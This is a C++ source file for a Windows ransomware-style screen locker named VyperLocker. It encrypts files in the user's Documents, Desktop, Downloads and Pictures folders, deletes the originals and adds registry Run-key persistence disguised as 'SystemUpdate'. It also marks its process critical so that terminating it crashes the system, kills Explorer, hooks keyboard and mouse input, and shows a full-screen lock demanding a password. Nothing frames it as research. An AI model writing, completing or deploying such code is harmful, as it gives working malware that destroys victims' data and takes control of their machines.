// language: C++, file: locker.cpp, target: Windows 10/11, MSVC/MinGW
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <bcrypt.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <random>
#include <chrono>
#include <thread>
#include <cstdio>
#include <cstring>
#include <tlhelp32.h>

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

namespace fs = std::filesystem;

static const wchar_t* WINDOW_CLASS = L"VyperLockerWnd";
static const wchar_t* WINDOW_TITLE = L"SYSTEM LOCKED";
static const char* MASTER_PASSWORD = "release2026";
static const char* ALT_PASSWORD    = "5638";
static const BYTE  SALT[16] = {0x13,0x37,0xAB,0xCD,0x42,0x99,0xEE,0x11,
                               0x22,0x33,0x44,0x55,0x66,0x77,0x88,0x90};

struct AesCtx {
    BCRYPT_ALG_HANDLE  hAlg = nullptr;
    BCRYPT_KEY_HANDLE  hKey = nullptr;
    BYTE iv[16] = {};
};

static bool AesInit(AesCtx& c, const BYTE key[32], const BYTE iv[16]) {
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&c.hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0)))
        return false;
    if (!BCRYPT_SUCCESS(BCryptSetProperty(c.hAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)BCRYPT_CHAIN_MODE_CTR, sizeof(BCRYPT_CHAIN_MODE_CTR), 0)))
        return false;
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(c.hAlg, &c.hKey, nullptr, 0,
        (PUCHAR)key, 32, 0)))
        return false;
    memcpy(c.iv, iv, 16);
    return true;
}

static bool AesCrypt(AesCtx& c, std::vector<BYTE>& data) {
    ULONG done = 0;
    std::vector<BYTE> out(data.size());
    if (!BCRYPT_SUCCESS(BCryptEncrypt(c.hKey, data.data(), (ULONG)data.size(),
        nullptr, c.iv, 16, out.data(), (ULONG)out.size(), &done, 0)))
        return false;
    data = std::move(out);
    return true;
}

static void DeriveKey(const std::string& password, const BYTE salt[16], BYTE out[32]) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_HASH_HANDLE hHash = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
    BCryptCreateHash(hAlg, &hHash, nullptr, 0, nullptr, 0, 0);
    BCryptHashData(hHash, (PUCHAR)password.data(), (ULONG)password.size(), 0);
    BCryptHashData(hHash, (PUCHAR)salt, 16, 0);
    BCryptFinishHash(hHash, out, 32, 0);
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hAlg, 0);
}

static BYTE g_key[32];
static BYTE g_iv[16];
static std::vector<fs::path> g_roots;
static std::vector<fs::path> g_encrypted;

static void EncryptFile(const fs::path& p, AesCtx& ctx) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" ||
        ext == L".sys" || ext == L".drv") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<BYTE> data((std::istreambuf_iterator<char>(in)),
                            std::istreambuf_iterator<char>());
    in.close();
    if (data.empty()) return;
    if (!AesCrypt(ctx, data)) return;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write((char*)data.data(), data.size());
    out.close();
    fs::remove(p, ec);
    g_encrypted.push_back(p);
}

static void DecryptFile(const fs::path& p, AesCtx& ctx) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<BYTE> data((std::istreambuf_iterator<char>(in)),
                            std::istreambuf_iterator<char>());
    in.close();
    if (data.empty()) return;
    if (!AesCrypt(ctx, data)) return;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write((char*)data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}

static void EncryptDirectory(const fs::path& root, AesCtx& ctx) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root,
            fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        if (g_encrypted.size() >= 500) break;
        try { EncryptFile(e.path(), ctx); } catch (...) {}
    }
}

static void DecryptAllRoots(AesCtx& ctx) {
    for (auto& r : g_roots) {
        std::error_code ec;
        for (auto& e : fs::recursive_directory_iterator(r,
                fs::directory_options::skip_permission_denied, ec)) {
            if (ec) continue;
            if (e.path().extension() == L".locked") {
                try { DecryptFile(e.path(), ctx); } catch (...) {}
            }
        }
    }
}

static void InstallPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        RegSetValueExW(hKey, L"SystemUpdate", 0, REG_SZ,
            (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}

static std::string g_input;
static bool g_unlocked = false;
static HHOOK g_kbHook = nullptr;
static HHOOK g_mouseHook = nullptr;
static HWND g_hwnd = nullptr;

static bool CheckPassword(const std::string& input) {
    BYTE d[32], e1[32], e2[32];
    DeriveKey(input, SALT, d);
    DeriveKey(MASTER_PASSWORD, SALT, e1);
    DeriveKey(ALT_PASSWORD, SALT, e2);
    return memcmp(d, e1, 32) == 0 || memcmp(d, e2, 32) == 0;
}

static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if ((k->vkCode >= 0x30 && k->vkCode <= 0x39) ||
                (k->vkCode >= 0x41 && k->vkCode <= 0x5A) ||
                (k->vkCode >= 0x60 && k->vkCode <= 0x69) ||
                k->vkCode == VK_BACK || k->vkCode == VK_RETURN ||
                k->vkCode == VK_SPACE || k->vkCode == VK_OEM_1 ||
                k->vkCode == VK_OEM_2 || k->vkCode == VK_OEM_3 ||
                k->vkCode == VK_OEM_4 || k->vkCode == VK_OEM_5 ||
                k->vkCode == VK_OEM_6 || k->vkCode == VK_OEM_7) {
                return CallNextHookEx(nullptr, nCode, wParam, lParam);
            }
            return 1;
        }
        if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) return 1;
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

static LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP ||
            wParam == WM_MBUTTONDOWN || wParam == WM_MBUTTONUP) {
            return 1;
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE:
        ShowCursor(FALSE);
        return 0;

    case WM_CHAR: {
        if (g_unlocked) return 0;
        wchar_t ch = (wchar_t)w;
        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            if (CheckPassword(g_input)) {
                g_unlocked = true;
                AesCtx ctx;
                if (AesInit(ctx, g_key, g_iv)) DecryptAllRoots(ctx);
                InvalidateRect(h, nullptr, TRUE);
            } else {
                g_input.clear();
                MessageBeep(MB_ICONERROR);
            }
        } else if (ch >= 32 && ch < 127 && g_input.size() < 64) {
            g_input.push_back((char)ch);
        }
        InvalidateRect(h, nullptr, TRUE);
        return 0;
    }

    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(8, 8, 12));
        FillRect(dc, &r, bg);
        DeleteObject(bg);
        SetBkMode(dc, TRANSPARENT);

        SetTextColor(dc, RGB(220, 30, 40));
        HFONT f1 = CreateFontW(96, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET,
            OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f1);
        RECT rt = r; rt.top += 80;
        DrawTextW(dc, L"SYSTEM LOCKED", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
        SelectObject(dc, old);
        DeleteObject(f1);

        if (!g_unlocked) {
            SetTextColor(dc, RGB(200, 200, 200));
            HFONT f2 = CreateFontW(32, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET,
                OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            SelectObject(dc, f2);
            RECT r2 = r; r2.top += 260;
            DrawTextW(dc, L"Your files are encrypted.", -1, &r2, DT_CENTER | DT_SINGLELINE);
            r2.top += 50;
            DrawTextW(dc, L"Enter password to decrypt:", -1, &r2, DT_CENTER | DT_SINGLELINE);
            r2.top += 40;
            r2.left = r.right / 2 - 200;
            r2.right = r.right / 2 + 200;
            r2.bottom = r2.top + 60;
            HBRUSH box = CreateSolidBrush(RGB(26, 26, 34));
            HPEN pen = CreatePen(PS_SOLID, 3, RGB(220, 30, 40));
            HBRUSH oldb = (HBRUSH)SelectObject(dc, box);
            HPEN oldp = (HPEN)SelectObject(dc, pen);
            Rectangle(dc, r2.left, r2.top, r2.right, r2.bottom);
            SelectObject(dc, oldb); SelectObject(dc, oldp);
            DeleteObject(box); DeleteObject(pen);
            SetTextColor(dc, RGB(255, 255, 255));
            std::wstring masked(g_input.size(), L'*');
            RECT rt2 = r2;
            DrawTextW(dc, masked.c_str(), -1, &rt2, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old);
            DeleteObject(f2);
        } else {
            SetTextColor(dc, RGB(30, 220, 80));
            HFONT f3 = CreateFontW(64, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET,
                OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            SelectObject(dc, f3);
            RECT r3 = r; r3.top += 260;
            DrawTextW(dc, L"UNLOCKED", -1, &r3, DT_CENTER | DT_SINGLELINE);
            SelectObject(dc, old);
            DeleteObject(f3);
            std::thread([]{
                std::this_thread::sleep_for(std::chrono::seconds(2));
                PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
            }).detach();
        }
        EndPaint(h, &ps);
        return 0;
    }

    case WM_CLOSE:
        if (g_unlocked) { ShowCursor(TRUE); DestroyWindow(h); }
        return 0;

    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

static void ProtectProcess() {
    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken)) {
        TOKEN_PRIVILEGES tp;
        tp.PrivilegeCount = 1;
        LookupPrivilegeValueW(nullptr, SE_DEBUG_NAME, &tp.Privileges[0].Luid);
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), nullptr, nullptr);
        CloseHandle(hToken);
    }
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (ntdll) {
        typedef NTSTATUS (NTAPI *NtSetInformationProcess_t)(HANDLE, ULONG, PVOID, ULONG);
        auto NtSetInformationProcess = (NtSetInformationProcess_t)
            GetProcAddress(ntdll, "NtSetInformationProcess");
        if (NtSetInformationProcess) {
            ULONG breakOnTermination = 1;
            NtSetInformationProcess(GetCurrentProcess(), 0x1D,
                &breakOnTermination, sizeof(breakOnTermination));
        }
    }
}

static void KillExplorer() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (p) { TerminateProcess(p, 0); CloseHandle(p); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static void ClipToScreen(HWND h) {
    RECT rc;
    GetClientRect(h, &rc);
    POINT tl = {rc.left, rc.top};
    POINT br = {rc.right, rc.bottom};
    ClientToScreen(h, &tl);
    ClientToScreen(h, &br);
    RECT clip = {tl.x, tl.y, br.x, br.y};
    ClipCursor(&clip);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"VyperLockerMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    ProtectProcess();
    InstallPersistence();

    std::random_device rd;
    std::mt19937 gen(rd());
    for (int i = 0; i < 16; i++) g_iv[i] = (BYTE)(gen() & 0xFF);
    DeriveKey(MASTER_PASSWORD, SALT, g_key);

    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (fs::exists(p, ec)) g_roots.push_back(p);
        }
    }

    AesCtx ctx;
    if (AesInit(ctx, g_key, g_iv)) {
        for (auto& r : g_roots) EncryptDirectory(r, ctx);
    }

    KillExplorer();

    HINSTANCE hi = GetModuleHandleW(nullptr);
    g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, hi, 0);
    g_mouseHook = SetWindowsHookExW(WH_MOUSE_LL, MouseProc, hi, 0);

    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = nullptr;
    wc.lpszClassName = WINDOW_CLASS;
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);

    g_hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        WINDOW_CLASS, WINDOW_TITLE,
        WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh,
        nullptr, nullptr, hInst, nullptr
    );

    SetWindowPos(g_hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);
    ClipToScreen(g_hwnd);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    if (g_kbHook) UnhookWindowsHookEx(g_kbHook);
    if (g_mouseHook) UnhookWindowsHookEx(g_mouseHook);
    ClipCursor(nullptr);
    ShowCursor(TRUE);
    ShellExecuteW(nullptr, L"open", L"explorer.exe", nullptr, nullptr, SW_SHOW);
    return 0;
}
